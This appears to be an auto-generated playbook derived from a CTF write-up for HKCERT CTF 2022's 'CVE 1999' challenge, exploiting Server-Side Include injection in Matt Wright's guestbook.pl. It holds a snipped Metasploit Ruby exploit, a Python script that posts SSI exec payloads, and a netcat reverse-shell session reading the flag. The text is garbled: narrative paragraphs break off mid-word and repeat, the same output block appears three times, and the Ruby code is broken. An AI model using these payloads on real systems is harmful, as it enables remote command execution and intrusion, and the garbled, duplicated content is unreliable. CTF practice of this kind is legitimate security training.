# CVE 1999

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-68889625312DB04F`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2022/Web/CVE-1999/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2022/Web/CVE-1999/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HKCERT CTF 2022
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆ Challenge difficulty: ★★☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆ Challenge difficulty: ★★☆☆☆

## Objective

Reproduce the documented solution for CVE 1999 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

netcat, python

## Phases

### flag_recovery: Find the flag

Home page: In here, we can see this is a guestbook which created by Matt Wright. addguest.html: Also, we can send a POST request to /~matt/cgi-bin/guestbook.pl. Let's use searchsploit to see is there any public exploits! Looks like it's vulnerable to Server-Side Include (SSI)! We can use searchsploit -m to mirror the exploit script: Snipped 16914.rb exploit script: Hmm... Looks like the <!--#exec cmd="payload_here" is the payload! Let's write a simple python script to automate that! Now, when yo

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# searchsploit Matt Wright Guestbook
------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                           |  Path
------------------------------------------------------------------------- ---------------------------------
Matt Wright Guestbook 2.3.1 - Guestbook.pl Multiple HTML Injection Vulne | cgi/webapps/27594.txt
The Matt Wright Guestbook.pl - Arbitrary Command Execution (Metasploit)  | cgi/webapps/16914.rb
The Matt Wright Guestbook.pl 2.3.1 - Server-Side Include                 | cgi/webapps/9907.rb
------------------------------------------------------------------------- ---------------------------------

**Expected:** ┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# searchsploit -m 16914
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 59618
whoami;hostname;id
daemon
chal29-cve-1999-0
uid=1(daemon) gid=1(daemon) groups=1(daemon)

ls -lah /
[...]
-r--r--r--   1 root root   54 Oct 30 03:53 flag
[...]

cat /flag
<REDACTED_FLAG>

### flag_recovery: Find the flag (command 2)

Home page: In here, we can see this is a guestbook which created by Matt Wright. addguest.html: Also, we can send a POST request to /~matt/cgi-bin/guestbook.pl. Let's use searchsploit to see is there any public exploits! Looks like it's vulnerable to Server-Side Include (SSI)! We can use searchsploit -m to mirror the exploit script: Snipped 16914.rb exploit script: Hmm... Looks like the <!--#exec cmd="payload_here" is the payload! Let's write a simple python script to automate that! Now, when yo

```ruby
def exploit
		realname	= rand_text_alphanumeric(20)
		email		= rand_text_alphanumeric(20)
		city		= rand_text_alphanumeric(20)
		state		= rand_text_alphanumeric(20)
		country 	= rand_text_alphanumeric(20)

		sploit = Rex::Text.uri_encode(" datastore['URI'],
			'method'  => 'POST',
			'data'    => "realname=#{realname}&username=#{email}&city=#{city}&state=#{state}&country=#{country}&comments=#{sploit}",
		}, 25)

		req2 = send_request_raw({
			'uri'     => datastore['URIOUT'],
		}, 25)

	end
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# searchsploit -m 16914
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 59618
whoami;hostname;id
daemon
chal29-cve-1999-0
uid=1(daemon) gid=1(daemon) groups=1(daemon)

ls -lah /
[...]
-r--r--r--   1 root root   54 Oct 30 03:53 flag
[...]

cat /flag
<REDACTED_FLAG>

### flag_recovery: Find the flag (command 3)

Home page: In here, we can see this is a guestbook which created by Matt Wright. addguest.html: Also, we can send a POST request to /~matt/cgi-bin/guestbook.pl. Let's use searchsploit to see is there any public exploits! Looks like it's vulnerable to Server-Side Include (SSI)! We can use searchsploit -m to mirror the exploit script: Snipped 16914.rb exploit script: Hmm... Looks like the <!--#exec cmd="payload_here" is the payload! Let's write a simple python script to automate that! Now, when yo

```py
#!/usr/bin/env python3

import requests
import string
import random
import sys
import urllib.parse

def main(payload):
	url = 'http://chal-a.hkcert22.pwnable.hk:28229/~matt/'
	payload = sys.argv[1]
	data = {
	'realname': ''.join(random.choices(string.ascii_letters, k=20)),
	'username': ''.join(random.choices(string.ascii_letters, k=20)),
	'url': ''.join(random.choices(string.ascii_letters, k=20)),
	'city': ''.join(random.choices(string.ascii_letters, k=20)),
	'state': ''.join(random.choices(string.ascii_letters, k=20)),
	'country': ''.join(random.choices(string.ascii_letters, k=20)),
	'comments': payload
}
	requests.post(url + 'cgi-bin/guestbook.pl', data=data)
	#requests.get(url + 'guestbook.html')

if __name__ == '__main__':
	if len(sys.argv) > 1:
		payload = sys.argv[1]
		main(payload)
	else:
		print(f'Usage: {sys.argv[0]} ')
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# searchsploit -m 16914
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
...
┌──(root🌸siunam)-[~/ctf/HKCERT-CTF-2022/Web/CVE-1999]
└─# nc -lnvp 1337
listening on [any] 1337 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 59618
whoami;hostname;id
daemon
chal29-cve-1999-0
uid=1(daemon) gid=1(daemon) groups=1(daemon)

ls -lah /
[...]
-r--r--r--   1 root root   54 Oct 30 03:53 flag
[...]

cat /flag
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2022/Web/CVE-1999/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2022/Web/CVE-1999/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
